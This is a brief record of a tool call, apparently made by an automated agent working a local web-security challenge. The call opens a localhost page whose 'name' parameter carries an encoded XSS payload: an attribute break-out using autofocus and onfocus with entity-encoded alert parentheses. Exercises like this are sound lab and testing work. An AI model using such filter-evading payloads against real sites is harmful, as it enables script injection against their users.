# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在真实 Chrome 中打开含 XSS 载荷的 URL","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xbox104","timeout":30,"url":"http://127.0.0.1:32957/page?name=%22+autofocus+onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+x%3D%22"},"identifier":"browser_open_xss"}
```

